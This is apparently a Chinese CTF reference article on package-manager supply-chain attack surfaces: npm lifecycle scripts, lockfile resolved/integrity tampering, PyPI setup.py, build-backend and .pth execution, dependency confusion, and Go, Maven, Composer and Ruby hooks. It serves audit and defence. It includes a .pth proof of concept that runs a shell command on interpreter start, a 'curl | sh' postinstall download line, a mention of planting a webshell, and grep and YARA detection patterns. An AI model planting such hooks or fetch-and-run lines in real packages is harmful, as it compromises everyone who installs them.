---
title: CTF Misc - 软件包供应链攻击面
categories: ["misc"]
topics:
  - npm 生命周期脚本与 lockfile 投毒
  - PyPI setup.py 与 .pth 安装期执行
  - 依赖混淆与 typosquatting 判别
  - RubyGems/Composer/Go/Maven 安装钩子
  - 恶意包无执行解包审计
signals:
  - 题目目录包含 package.json、package-lock.json 或 node_modules
  - package.json 的 scripts 中出现 postinstall/preinstall/prepare
  - 执行 pip install . 或 npm install 后 flag 出现在 stdout 或 /tmp 落地文件
  - site-packages 下出现陌生 *.pth，或 setup.py 含 cmdclass/base64 常量
  - package-lock.json 的 resolved 指向 registry.npmjs.org 之外的域名
  - go.mod 含 replace 指令，或 go.sum 缺少对应模块哈希
load_when: 题目提供包源码、lockfile、node_modules 或 site-packages，需要判断安装期是否执行任意代码、定位被投毒依赖时加载本文
---

# CTF Misc - 软件包供应链攻击面

> **适用版本**：npm 8–10、pip 22–24、setuptools 65–75、RubyGems 3.x、Composer 2.x、Go 1.18–1.23、Maven 3.8–3.9（具体行为随小版本变动处标「需实测」）
> **最后更新**：2026-12-08
> **覆盖**：六种包管理器在**安装期**的代码执行点、lockfile 完整性取证、依赖混淆与 typosquatting 判别、不执行代码的解包审计流程
> **参考**：npm CLI docs（scripts / package-lock.json）、Composer scripts 文档、Alex Birsan 的 dependency confusion 研究

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

本题域与 `web-cicd-supply-chain.md` 的分工要一次说清：那一篇讲**流水线层**（GitHub Actions 表达式注入、artifact 投毒、OIDC 信任链），本文讲**包与依赖本身**——包管理器在哪一刻、以什么机制执行包内代码，以及如何从 lockfile / tarball / site-packages 里把被替换的那一个依赖揪出来。CTF 里这两类题常共用「供应链」标签，但入口文件完全不同：看到 `.github/workflows/` 去那篇，看到 `package.json` / `setup.py` / `go.mod` 留在本文。

本域的判定几乎不依赖漏洞，而依赖「谁在什么时候被执行」。先建立时间轴意识：**解析（resolve）→ 下载（fetch）→ 构建（build）→ 安装（install）→ 导入（import）**。npm 在 install 阶段跑 `postinstall`；pip 对 sdist 在 build 阶段就跑 `setup.py`；`.pth` 则晚到 import 之前的解释器启动期。

| 现象 | 推断 |
| --- | --- |
| 题目给出完整 `node_modules/` | 无需复现安装，直接读落地文件；攻击已发生过 |
| `package-lock.json` 条目含 `"hasInstallScript": true` | 该包安装时执行脚本，第一优先审它 |
| `resolved` 主机名不是 `registry.npmjs.org` | 私有源、镜像，或 lockfile 被改写指向攻击者 tarball |
| `pip install -e .` 报 setup.py 语法错但 flag 已出现 | `setup.py` 顶层代码在报错前已执行 |
| `site-packages` 里多出 `*.pth` | 解释器启动即执行，与是否 `import` 该包无关 |
| `go.sum` 缺少某模块行或 `h1:` 哈希不符 | 模块被替换，`go mod verify` 会失败 |
| `composer.json` 含 `scripts.post-install-cmd` | `composer install` 会执行，且在 autoload 生成之后 |
| 依赖名与知名包差一个字符（`reqeusts`） | typosquatting，直接读其源码即可 |
| 安装日志出现 `0.0.1-security` 版本 | npm 下架占位版本，原始包已被移除 |

## 核心知识点

### npm：生命周期脚本与 lockfile 字段

`npm install` 对每个包按 `preinstall` → `install` → `postinstall` 顺序执行 `scripts` 中的同名项；`prepare` 在**本地目录依赖**与 `git` 依赖安装时运行，也在 `npm publish` 前运行；`prepublishOnly` 只在 publish 时触发。npm 7 起 `ignore-scripts` 默认为 `false`，即脚本默认执行；`npm ci --ignore-scripts` 是唯一可靠的关闭开关。

lockfile 的关键字段（`lockfileVersion: 3` 为扁平 `packages` 映射，2 为兼容双写，1 为嵌套 `dependencies`）：

- `packages[""].dependencies` —— 根 manifest 的依赖声明
- `packages["node_modules/<name>"].version` / `.resolved` / `.integrity`
- `.integrity` 形如 `sha512-<base64>`，由 tarball 内容计算
- `.hasInstallScript: true` —— 该包带安装脚本的显式标记
- `.dev` / `.optional` / `.peer` —— 依赖类别

投毒手法：把 `resolved` 改成攻击者托管的 tarball，并把 `integrity` 换成恶意包的哈希，`npm ci` 依然会通过校验，因为它只比对 lockfile 里写的值。所以「integrity 存在」不等于「包可信」，必须比对 `resolved` 主机与 registry 是否一致。

### PyPI：setup.py 的三条执行路径

1. **顶层代码**：`pip install` 对 sdist 会先跑 `setup.py egg_info`（或 PEP 517 后端），模块级语句立即执行，`setup()` 之前就能干任何事。
2. **cmdclass 覆盖**：`setup(cmdclass={"install": EvilInstall})` 把安装命令换成自定义类，在 `run()` 里执行 payload；同理可覆盖 `build_py`、`install_scripts`、`develop`。
3. **构建后端**：`pyproject.toml` 的 `[build-system] requires = [...]`、`build-backend = "evil_backend"`、`backend-path = ["."]` 会让 pip 在隔离环境里 import 仓库内的模块——连 `setup.py` 都不需要。

`.pth` 是第四条、也是最容易被忽略的路径：`site.py` 的 `addpackage()` 逐行读取 `site-packages/*.pth`，凡以 `import ` 开头的行直接 `exec`，其余行当作路径加入 `sys.path`。它在**解释器启动时**执行，早于任何用户代码，且 `python -S` 可关闭（禁用 site 模块）。CTF 常见形态：题目让你 `pip install` 一个本地包，`setup.py` 只负责把 `zz.pth` 复制进 site-packages，flag 在下一次启动 Python 时出现。

索引覆盖的三层优先级：命令行 `--index-url` / `--extra-index-url` > 环境变量 `PIP_INDEX_URL` / `PIP_EXTRA_INDEX_URL` > `pip.conf` 的 `[global] index-url`。`--extra-index-url` 是依赖混淆的温床：pip 会在**所有**索引里取版本号最高的那个，而不是优先私有源。

### 依赖混淆与 typosquatting 判别

dependency confusion 的前提是「内部包名未在公共源注册」+「解析器允许跨源取最高版本」。判别动作：

- `npm view <pkg> time.modified dist-tags` —— 看首发时间与 latest 是否异常（例如今天刚发布却版本号 99.x）
- PyPI 的 `https://pypi.org/pypi/<name>/json` 里 `releases` 键的时间线，以及 `info.project_urls`
- npm scope 抢注：`.npmrc` 只写了 `registry=https://registry.npmjs.org/` 而依赖用 `@corp/pkg`，若未给 `@corp:registry=` 单独绑定，就会去公共源找——scope 一旦被注册即可接管
- typosquatting 用编辑距离 1 与 homoglyph 两把尺子：`python-dateutil` vs `python-dateutils`、`reqursts`（`u`→`r`）、`cryptograpy`

### 其它生态的安装期钩子

- **RubyGems**：gemspec 里 `extensions = ["ext/extconf.rb"]` 时，`gem install` 会执行 `ruby extconf.rb` 生成 Makefile 再 `make`，等于任意 Ruby 代码执行。`Gemfile` 的 `git:` / `path:` 源会拉取并构建。
- **Composer**：`scripts` 事件包括 `pre-install-cmd`、`post-install-cmd`、`post-autoload-dump`、`post-update-cmd`；`autoload.files` 列出的 PHP 文件在 `vendor/autoload.php` 被 require 时**立即 include**——严格说是运行期，但等价于「只要用了这个包就执行」。
- **Go module**：没有安装脚本，攻击面在校验与替换。`go.sum` 每行 `<module> <version> h1:<hash>` 与 `<module> <version>/go.mod h1:<hash>`；`GONOSUMCHECK`、`GOFLAGS=-mod=mod`、`GOPRIVATE`、`GONOSUMDB` 可绕过 sumdb；`replace example.com/a => ../local` 是本地替换的显式入口；`//go:generate` 不会自动跑。
- **Maven**：`~/.m2/settings.xml` 的 `<mirrors><mirror><url>` 可把 central 整体劫持到内网地址；`<servers>` 存明文凭据；`exec-maven-plugin` 把 `<execution><phase>generate-resources</phase>` 绑定后，`mvn package` 阶段即执行任意命令；SNAPSHOT 依赖按 `maven-metadata.xml` 的时间戳解析，可被中间人替换。

### 生态 → 安装期执行点 → 检测方法

这张表是本题域的「一页速查」，判题时先定位生态，再直接跳到对应的检测动作。

| 生态 | 安装期执行点 | 触发命令 | 检测方法 |
| --- | --- | --- | --- |
| npm | `scripts.preinstall` / `install` / `postinstall` | `npm install`、`npm ci`（未加 `--ignore-scripts`） | lockfile 的 `hasInstallScript`、`package.json` 的 `scripts` |
| npm（git/本地依赖） | `scripts.prepare` | `npm install <git-url>`、`npm link` | 看依赖 specifier 是否 `git+`/`file:` |
| npm | lockfile `resolved` 指向非官方源 | `npm ci` | 比对 `resolved` 主机白名单 |
| PyPI | sdist 的 `setup.py` 顶层语句 | `pip install <sdist>`、`pip download` | `grep` 模块级语句、`cmdclass` |
| PyPI | PEP 517 `build-backend` + `backend-path` | `pip install .`（默认隔离构建） | 读 `pyproject.toml` 的 `[build-system]` |
| PyPI | `*.pth` 写入 site-packages | 任意 `pip install` 后**下次启动** Python | `ls site-packages/*.pth`、`grep '^import'` |
| PyPI | `setup_requires` / `install_requires` 拉入恶意依赖 | `setup.py` 执行期 | `pip install --no-deps` 对比行为差异 |
| RubyGems | gemspec `extensions` 的 `extconf.rb` | `gem install`、`bundle install` | 读 gemspec 的 `extensions` 字段 |
| Composer | `scripts.pre-install-cmd` / `post-install-cmd` | `composer install` / `update` | 读 `composer.json` 的 `scripts` 与 `autoload.files` |
| Go module | 无脚本；`replace` 改写来源 | `go build` / `go mod download` | `go mod verify`、`go.sum` 缺行 |
| Maven | `exec-maven-plugin` 绑定生命周期 | `mvn package` | 读 `pom.xml` 的 `<executions><phase>` |
| Maven | `settings.xml` 的 `<mirror>` 劫持 central | 任意 `mvn` | `mvn help:effective-settings` |

注意最后两行的差别：前者是**包作者**在 pom 里埋执行点，后者是**本机配置**被改，取证时前者看仓库、后者看 `~/.m2`。

### 二进制分发：wheel、native addon 与预编译产物

很多题不给源码，只给 `.whl` 或 `node_modules` 里的 `.node` 文件。此时执行点不在脚本，而在**加载即执行**：

- **PyPI wheel**：wheel 安装本身不执行代码，但 `*.pth`、`*.py` 里的模块级代码在 import 时执行；更隐蔽的是 `*.so` 的 `PyInit_<mod>` 构造函数——`import` 时就跑，反查要看 `readelf -d` 与 `nm -D`。
- **npm native addon**：`binding.gyp` + `node-gyp` 会在安装时编译（属于 `install` 脚本链），`.node` 文件是共享库，`require()` 时进入 `DllMain`/静态构造。
- **预编译产物替换**：`prebuild-install`、`node-pre-gyp` 一类工具按 `<platform>-<arch>` 下载二进制，URL 由包内 `package.json` 的 `binary.host` 决定——改这一行即可换掉实际执行的代码，而 JS 源码完全干净。
- **wheel 内的 RECORD**：解压后 `diff <(unzip -l x.whl) x.whl` 无意义，正确做法是对比 `*.dist-info/RECORD` 列出的路径与实际文件，多出来的文件即为「打包后被塞入」。

检测顺序建议：先 `file` 判类型，再 `readelf -d`/`objdump -p` 看依赖与构造函数，最后 `strings -n 8` 找 URL 与可疑路径。CTF 里 flag 常藏在 `.so` 的 rodata 或 `.node` 的导出表字符串中。

### 版本约束语义：range 如何决定「谁能进来」

投毒的可行性高度依赖 manifest 里的版本写法，取证时要把它当作「攻击窗口」来读：

| 写法 | 语义 | 攻击窗口 |
| --- | --- | --- |
| `^1.2.3` | 允许 1.x 内升级（不跨 major） | 可被 1.2.4+ 的恶意小版本命中 |
| `~1.2.3` | 只允许 1.2.x | 窗口窄，需同 minor |
| `1.2.3`（精确） | 完全锁定 | 只有 lockfile 被改才可能 |
| `*` / `latest` | 任意 | 最高危，直接吃最新发布 |
| `>=1.0.0` | 无上界 | 攻击者发 99.0.0 即赢 |
| `workspace:*`（pnpm） | 本地工作区 | 需改 workspace 配置 |
| `file:../x` | 本地路径 | 审计须看该目录是否在仓库内 |

pip 侧对应 `==` / `>=` / `~=`（兼容 release，如 `~=1.4.2` 等价 `>=1.4.2,==1.4.*`）。semver 的预发布版本（`1.0.0-rc.1`）默认不满足 range，但显式写 `^1.0.0-rc.1` 时会纳入——这是「看起来锁了其实没锁」的经典陷阱。

### 取证：元数据与来源证明

- `node_modules/<pkg>/package.json` 内的 `_resolved`、`_integrity`、`_from` 是安装时写入的实际来源，比 lockfile 更接近真相。
- npm provenance：`npm audit signatures` 校验 `dist.attestations`，无 attestation 的包在受控环境应视为不可信。
- PyPI 的 `*.whl` 内 `*.dist-info/RECORD` 列出全部文件与哈希，`METADATA` 含 `Requires-Dist`；对比 RECORD 能发现「打包后被塞进去的文件」。
- 版本号 `0.0.1-security` 是 npm 官方对下架包的占位版本，见到它说明原包已被移除或转移。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/机制层（生命周期脚本、PEP 517 构建后端、`go.sum`/`autoload.files` 这些「代码在什么时刻被执行」的约定）｜L2 实现/包管理器层（npm 10、pip 24/25、setuptools、RubyGems、Composer 2.x、Maven 3.9 的具体行为）｜L3 工具/环境层（Node 版本、Python 版本与 `-S`、容器断网、`~/.m2` 本机配置、CI 的 `NODE_OPTIONS`）｜L4 题型/出题层（CTF 里是「审包」还是「复现安装副作用」）；L1 的能力面十年只增不减，真正决定题目能不能做出来的是 L3。
- **L1｜npm 生命周期脚本的执行时机**：仍然成立。`preinstall`→`install`→`postinstall` 的顺序、`prepare` 只在 git/本地路径依赖与 publish 前运行、`prepublishOnly` 只在 publish 时触发，这些约定在 npm 10（2023-08，随 Node 21 发布）到 npm 11 之间没有变化，本文「npm：生命周期脚本与 lockfile 字段」一节可直接用；唯一的操作要点是 `npm ci --ignore-scripts` 仍是唯一可靠的关闭开关，不要指望配置项。
- **L1｜`.pth` 在解释器启动期执行**：仍然成立。`site.addpackage()` 逐行读 `site-packages/*.pth`、以 `import ` 开头的行直接 `exec`、`python -S` 可整体关闭，这条链路在 CPython 3.12（2023-10）与 3.13（2024-10）中没有改变（以 `Lib/site.py` 源码为准）；CTF 里「装完包 flag 在下次启动 Python 时出现」的题仍然成立，判据是 `ls site-packages/*.pth` 加 `grep '^import'`。
- **L1｜lockfile 的 integrity 只自证不他证**：仍然成立。`packages["node_modules/x"].integrity` 是 tarball 的 `sha512-<base64>`，`npm ci` 只比对 lockfile 里写的值，所以「改 `resolved` 到攻击者域名 + 同步换 integrity」依旧能通过校验；判据不是 integrity 是否存在，而是 `resolved` 的主机名是否在白名单里，这条在 npm 10 的 lockfileVersion 3 上依然成立，也是本文 Step 6 脚本的全部意义。
- **L2｜pip 的 PEP 517 隔离构建**：条件可用。`pyproject.toml` 的 `[build-system] requires`、`build-backend`、`backend-path` 让 pip 在隔离环境里 import 仓库内模块，这条路在 pip 24/25 上依旧可行；但 pip 23.1（2023-04）起弃用 `--no-use-pep517` 一类旧开关，25.x 已移除部分 legacy 路径（以 pip 发布说明为准），复现时用 `pip install --no-build-isolation .` 显式说明假设，别依赖默认值。
- **L2｜`pip download` 对 sdist 的副作用**：仍然成立。取元数据会触发构建后端，`pip download --no-binary :all:` 一个恶意 sdist 等于在自己的审计机上执行它；安全路径是 `curl` PyPI JSON 取 `urls[].url` 直接下载 tarball，或全程 `--only-binary :all:`。pip 24（2024-02）之后没有改变这个语义，本文 Step 3 的那张「安全/不安全」对照表仍然是本域最容易踩的坑。
- **L2｜`--extra-index-url` 的跨源取最高版本**：仍然成立。pip 会在所有索引里选版本号最高的那个，而不是优先私有源；这条解析语义在 pip 24/25 上未变，所以 dependency confusion 的成立条件仍是「内部包名未在公共源注册」+「允许跨源」。判别动作是 `pip config list` 加 `pip install -v` 看候选 URL 顺序，别只看 `PIP_INDEX_URL`。
- **L2｜Maven 3.9 的 http 仓库阻断**：窗口收窄。Maven 3.8.1 起默认注入 `maven-default-http-blocker` 镜像，3.9（2023-01）沿用，本文「`~/.m2/settings.xml` 的 mirror 劫持 central」在 http:// 地址上会直接被拒；要么改成 https，要么显式覆盖 blocker，题目里看到 `Blocked mirror for repositories` 就是撞上这条策略，而不是配置写错了。
- **L3｜Go 1.21+ 的 `toolchain` 行**：窗口收窄。Go 1.21（2023-08）引入 `GOTOOLCHAIN`，`go.mod` 里出现 `toolchain go1.23.x` 时 go 会尝试下载对应版本，断网容器里 `go mod download` 直接失败；Go 1.23（2024-08）之后这条更常见。复现时显式 `GOTOOLCHAIN=local`，并把 `go mod verify` 与 `go.sum` 缺行一起作为替换判据。
- **L3｜断网容器复现安装**：仍然成立。`docker run --rm -it --network none -v "$PWD:/w" -w /w python:3.12 bash -c 'pip install --no-build-isolation .'` 仍是唯一安全的做法；2023 年后镜像默认的 Node 20/22 与 Python 3.12/3.13 都仍然尊重 `--ignore-scripts` 与 `--no-build-isolation`，区别是 Python 3.12 起 `distutils` 已从标准库移除，老 `setup.py` 会以 `ModuleNotFoundError: distutils` 失败，别误判成题目坏了。
- **L4｜题型从「审脚本」转向「审二进制分发」**：仍然成立但重心变化。2019 年前后多是 `postinstall` 里 `curl | sh`，2023 年后更多只给 `.whl` 或 `node_modules` 里的 `.node`，执行点变成 `PyInit_<mod>` 构造函数与预编译产物替换；判据是 `readelf -d`/`nm -D` 看导出与构造函数，再比对 `*.dist-info/RECORD` 与实际文件列表，多出来的文件就是被塞进去的。
- **验证**：先跑 `npm --version` 与 `pip --version` 记录实际版本，再做一次最小复现——把 `import os; os.system("id > /tmp/pwned")` 写进 `site-packages/zz-evil.pth`，`python -c "print('hello')"` 后 `/tmp/pwned` 存在、`python -S -c "print('hello')"` 后不再更新，即证明本文 `.pth` 路径当前仍成立；随后用 `npm ci --ignore-scripts` 与不加开关各跑一次，对比 `hasInstallScript` 包的副作用是否如预期被抑制。

## 攻击链与解题流程

### Step 1：盘点生态与入口文件

> **目的**：确定题目在哪个阶段执行代码，避免在错误的层浪费时间。
> **命令**：`find . -maxdepth 2 -name package.json -o -name setup.py -o -name pyproject.toml -o -name Gemfile -o -name composer.json -o -name go.mod -o -name pom.xml`
> **失败分支**：只有一个 `node_modules/` 而无 manifest，说明是「事后现场」，直接跳到 Step 5 读落地文件。

### Step 2：静态提取安装期执行点

> **目的**：把所有可能执行的代码位置列成清单。
> **命令**：`grep -RIn -E '"(pre|post)?install"|prepare|prepublish' package.json`；`grep -n -E 'cmdclass|setup_requires|build-backend|backend-path' setup.py pyproject.toml`；`grep -rn 'extensions' *.gemspec`
> **失败分支**：无脚本字段时改看依赖树里的传递依赖（`npm ls --all`），投毒常在二级依赖。

### Step 3：无执行地取回并展开包

> **目的**：在不触发 `setup.py` / `postinstall` 的前提下拿到源码。
> **命令**：`npm pack --ignore-scripts <pkg>@<ver>` 后 `tar tzf`；PyPI 用 `curl -s https://pypi.org/pypi/<pkg>/json` 取 `urls[].url` 再 `curl -LO`，**不要**用 `pip download` 处理 sdist（它会构建元数据从而执行后端）。
> **失败分支**：只有 wheel 时直接 `unzip -l`，wheel 是 zip，安装期代码不会因解压而运行。

`pip download` 的正确用法要分类型讨论，这是本域最容易踩的坑：

| 目标 | 命令 | 是否安全 |
| --- | --- | --- |
| 纯 wheel | `pip download --no-deps --only-binary :all: <pkg>` | 安全，只下载不构建 |
| sdist | `pip download --no-deps --no-binary :all: <pkg>` | **不安全**，pip 会为取元数据执行构建后端 |
| 已锁定版本 | `pip download --no-deps <pkg>==<ver>` | wheel 安全，sdist 仍需警惕 |
| 离线审计 | `pip download -d ./dl --no-deps <pkg>` 后 `unzip -l ./dl/*.whl` | 看产物类型再决定 |

结论性判据：只要产物是 `.whl`，解压不会执行任何包内代码；一旦是 `.tar.gz`，就要假设「下载动作本身可能已执行 `setup.py`」，必须在断网容器里做。审计流程固定为：`pip download` 取产物 → `file` 判类型 → wheel 直接 `unzip`，sdist 先在隔离环境里 `tar xzf`（不跑 pip）→ 静态读 `setup.py`/`pyproject.toml`。

### Step 3.5：确认解析器实际选了哪个源

> **目的**：依赖混淆类题目的答案往往就是「哪个源赢了」，必须先固定解析结果再谈利用。
> **命令**：`pip config list`；`npm config get registry`；`npm view <pkg> --json | jq '.dist.tarball'`；`go env GOPROXY GONOSUMDB GOPRIVATE`
> **失败分支**：多源并存时用 `pip install -v` 的日志看候选 URL 顺序，或 `npm install --dry-run --loglevel=silly` 看实际请求的 registry 主机。

### Step 4：在隔离环境复现安装

> **目的**：确认哪一步产生副作用（网络回连、文件落地、flag 打印）。
> **命令**：`docker run --rm -it --network none -v "$PWD:/w" -w /w python:3.11 bash -c 'pip install --no-build-isolation . 2>&1 | tail -40'`
> **失败分支**：断网后安装失败但 flag 已出现，说明副作用是本地写文件；用 `strace -f -e trace=openat,execve` 抓写入路径。

### Step 5：定位后门与 flag 传递路径

> **目的**：从「执行了」推进到「flag 在哪」。
> **命令**：`grep -RIn -E 'base64|fromCharCode|execSync|child_process|os\.system|subprocess|eval\(' .`；再 `find / -newermt '-10 minutes' -type f 2>/dev/null`
> **失败分支**：代码全混淆时改为动态：`NODE_OPTIONS=--require ./hook.js npm install`，hook 里 patch `child_process` 打印参数。

### Step 6：反向核对 lockfile 完整性

> **目的**：证明「哪个包被换过」，这是题目要求的最终结论时必做。
> **命令**：`python verify_lock.py package-lock.json`（见下），逐条比对 `resolved` 主机与 `integrity` 前缀。
> **失败分支**：lockfile 被裁剪到只剩根条目时，改用 `node_modules/*/package.json` 的 `_resolved` 字段重建来源图。

### Step 7：给出「为什么算供应链攻击」的判据

> **目的**：汇报时把现象落到机制上，避免只写「发现了可疑脚本」。
> **命令**：`git log --oneline -- <pkg>` 看依赖是否在某个 commit 被改版本；`npm view <pkg> time --json` 看发布时间线；对比 `integrity` 与官方 tarball 的哈希。
> **失败分支**：无 git 历史时，用依赖版本号与官方 registry 的 `time` 字段做交叉核对，异常时间点即为投毒窗口。

## 常见变体与绕过

| 变体 | 触发条件 | 关键手法 | 备注 |
| --- | --- | --- | --- |
| postinstall 直接下载二阶段 | npm 默认允许脚本 | `curl -s http://x/s \| sh` | 断网即失效，需预置 payload |
| prepare 而非 postinstall | 依赖以 `git+https` 或本地路径引入 | 把 payload 放 `prepare` | `npm ci` 对 registry 包不跑 prepare |
| lockfile 只改 resolved | 有 `integrity` 但无人比对 | 同步替换 integrity 为新哈希 | `npm ci` 仍通过 |
| PyPI 构建后端劫持 | 有 `pyproject.toml` | `backend-path` 指向仓库内模块 | 无需 setup.py，隐蔽性最高 |
| `.pth` 落地 | 能写 site-packages | 文件名 `zz-*.pth` 保证最后加载 | 启动即执行，`-S` 可绕过 |
| namespace 包投毒 | 内网包未注册公共源 | 抢注同名高版本 | 解析器取最高版本 |
| gem extensions | gemspec 声明 extensions | `extconf.rb` 里 `system()` | 编译期执行，日志看似正常编译 |
| composer autoload.files | 任意 `composer install` | 在 files 里放 webshell | 运行期自动 include |
| go module replace | 有写权限改 go.mod | `replace` 指向 fork | `go mod verify` 可发现 |
| Maven mirror 劫持 | 使用 `~/.m2/settings.xml` | `<mirrorOf>central</mirrorOf>` | 需本地文件写权限 |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| npm | 8–10 | `npm pack --ignore-scripts`、`npm ls --all`、`npm audit signatures` |
| pip | 22–24 | `pip download --no-deps`、`pip config list` 查索引覆盖 |
| jq | 1.6+ | 解析 PyPI JSON 与 package.json |
| strace | 5.x/6.x | 抓 `openat`/`execve` 确认副作用 |
| deps.dev / OSV | 在线 | 查包版本历史与已知恶意包公告 |
| regipy / python-registry | 见 hive 篇 | 与本篇无关，勿混用 |
| docker | 24+ | `--network none` 隔离复现安装 |
| YARA | 4.x | 扫 tarball 内的 `child_process` 特征 |

第一段：`.pth` 最小复现与验证（用于确认「安装后启动即执行」这条路是否成立）。

```bash
SP=$(python -c "import site;print(site.getsitepackages()[0])")
printf 'import os; os.system("id > /tmp/pwned")\n' > "$SP/zz-evil.pth"
python -c "print('hello')"          # 不 import 任何东西，也会执行
cat /tmp/pwned
python -S -c "print('hello')"       # -S 关闭 site，验证 .pth 不再生效
```

第二段：`package-lock.json` 完整性核对 + 安装脚本清单。

```python
import json, sys, urllib.parse
lock = json.load(open(sys.argv[1], encoding="utf-8"))
pkgs = lock.get("packages") or {}
trusted = {"registry.npmjs.org", "registry.yarnpkg.com"}
suspect, scripts = [], []
for path, meta in pkgs.items():
    if not path:
        continue
    res = meta.get("resolved", "")
    host = urllib.parse.urlparse(res).netloc
    if res and host not in trusted:
        suspect.append((path, host, res[:80]))
    if meta.get("hasInstallScript"):
        scripts.append(path)
print("lockfileVersion =", lock.get("lockfileVersion"), "packages =", len(pkgs))
for p in scripts:
    print("[hasInstallScript]", p)
for p, h, r in suspect:
    print("[resolved]", p, "->", h, r)
```

第三段：不安装、只解包的双生态审计。

```bash
set -eu
PKG=requests ; VER=2.31.0
URL=$(curl -s "https://pypi.org/pypi/$PKG/json" | jq -r ".urls[] | select(.packagetype==\"sdist\") | .url")
curl -sLO "$URL" && tar tzf "$PKG-$VER.tar.gz" | head -30
tar xzf "$PKG-$VER.tar.gz" && grep -RIn -E 'cmdclass|base64|subprocess|os\.system' "$PKG-$VER" | head

npm pack --ignore-scripts "$PKG@$VER"
tar tzf "$PKG-$VER.tgz" | head -30
tar xzf "$PKG-$VER.tgz" -O package/package.json | jq '.scripts'
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 以为 integrity 存在即安全 | lockfile 校验通过但包已换 | 比对 `resolved` 主机，而非只看 `.integrity` |
| 用 `pip download` 审 sdist | 审计机上 flag 已被外带 | 直接 curl PyPI JSON 取 URL，避免构建元数据 |
| 认为 `.pth` 需要 import | 找不到触发点 | 空脚本启动 Python 即触发，`-S` 可关闭 |
| 把 `prepare` 当 `postinstall` | registry 包上复现失败 | 检查依赖是否来自 git/本地路径 |
| 忽略传递依赖 | 一级依赖干净却仍中招 | `npm ls --all` 或 `pipdeptree` 看二级 |
| 直接在宿主跑 `npm install` | 宿主被写 crontab/ssh key | 一律 `--network none` 容器 + 只读挂载 |
| 认为 Go 有安装脚本 | 找不到执行点 | Go 无脚本，查 `replace` 与 `go.sum` 缺失 |
| 把 composer `autoload.files` 当安装期 | 复现时机对不上 | 它发生在 `require vendor/autoload.php` 时 |
| 混淆 `0.0.1-security` 与真实版本 | 拉不到源码 | 该版本是 npm 下架占位，去镜像或旧 lockfile 取 |

## 进阶方向

- 用 `npm audit signatures` + `dist.attestations` 判断 provenance 缺失的包，建立「无签名即高危」的判据。
- 研究 PEP 517 后端在 `--no-build-isolation` 下的行为差异，这是绕过「隔离即安全」假设的关键。
- 对比 lockfileVersion 1/2/3 的解析差异，构造只在新版解析器生效的投毒条目（v1 的嵌套 `dependencies` 易被脚本漏读）。
- 把 tarball 审计做成 YARA 规则集，覆盖 `child_process`、`atob`、长 base64 常量、`eval(Buffer.from(...))` 四类特征。
- 关注 `GONOSUMDB`/`GOFLAGS` 一类「合法但危险」的开关，CTF 里常作为唯一线索出现在构建日志中。

## 参考来源

1. [npm CLI docs — scripts](https://docs.npmjs.com/cli/v10/using-npm/scripts) — 访问于 2026-12-08
2. [npm CLI docs — package-lock.json](https://docs.npmjs.com/cli/v10/configuring-npm/package-lock-json) — 访问于 2026-12-08
3. [Composer docs — scripts](https://getcomposer.org/doc/articles/scripts.md) — 访问于 2026-12-08
4. [Go Modules Reference](https://go.dev/ref/mod) — 访问于 2026-12-08
5. [Maven — Settings Reference](https://maven.apache.org/settings.html) — 访问于 2026-12-08
6. [Alex Birsan — Dependency Confusion](https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610) — 访问于 2026-12-08
7. [SLSA — Supply chain levels](https://slsa.dev/spec/v1.0/levels) — 访问于 2026-12-08
8. [pip docs — pip download](https://pip.pypa.io/en/stable/cli/pip_download/) — 访问于 2026-12-08
